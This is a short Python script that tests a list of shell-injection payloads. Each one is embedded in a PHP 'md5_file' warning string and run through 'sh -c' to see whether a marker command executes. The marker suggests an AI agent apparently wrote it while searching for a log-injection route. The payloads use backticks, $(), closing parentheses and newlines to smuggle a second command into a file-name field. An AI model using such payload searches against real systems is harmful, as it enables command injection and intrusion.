#!/usr/bin/env python3
from __future__ import annotations

import subprocess
from pathlib import Path


ROOT = Path(__file__).resolve().parent
OUT = ROOT / "shell_log_payload_search.out"


PREFIX = "PHP Warning: md5_file("
SUFFIX = "): Failed to open stream"


def try_payload(p: str) -> tuple[bool, str]:
    script = PREFIX + p + SUFFIX
    cp = subprocess.run(
        ["sh", "-c", script],
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        timeout=2,
    )
    combined = ("STDOUT=" + cp.stdout + "\nSTDERR=" + cp.stderr)[:300].replace("\n", "\\n")
    return cp.stdout.strip() == "CODEX_EXECUTED", combined


def main() -> None:
    candidates = [
        "/x\n echo CODEX_EXECUTED\n",
        "); echo CODEX_EXECUTED; #",
        ");\necho CODEX_EXECUTED\n#",
        ")); echo CODEX_EXECUTED; #",
        "$(:); echo CODEX_EXECUTED; #",
        "`echo CODEX_EXECUTED`; #",
        "$(echo CODEX_EXECUTED); #",
        "x); echo CODEX_EXECUTED; #",
        "x) ; echo CODEX_EXECUTED; #",
        "x\\); echo CODEX_EXECUTED; #",
        "x' ; echo CODEX_EXECUTED; #",
        "x\" ; echo CODEX_EXECUTED; #",
        "x){}; echo CODEX_EXECUTED; #",
        "x){ echo CODEX_EXECUTED; }; #",
    ]
    lines = []
    for cand in candidates:
        ok, out = try_payload(cand)
        lines.append(f"ok={ok} payload={cand!r} output={out}")
    OUT.write_text("\n".join(lines) + "\n")
    print(OUT)
    print("\n".join(lines))


if __name__ == "__main__":
    main()
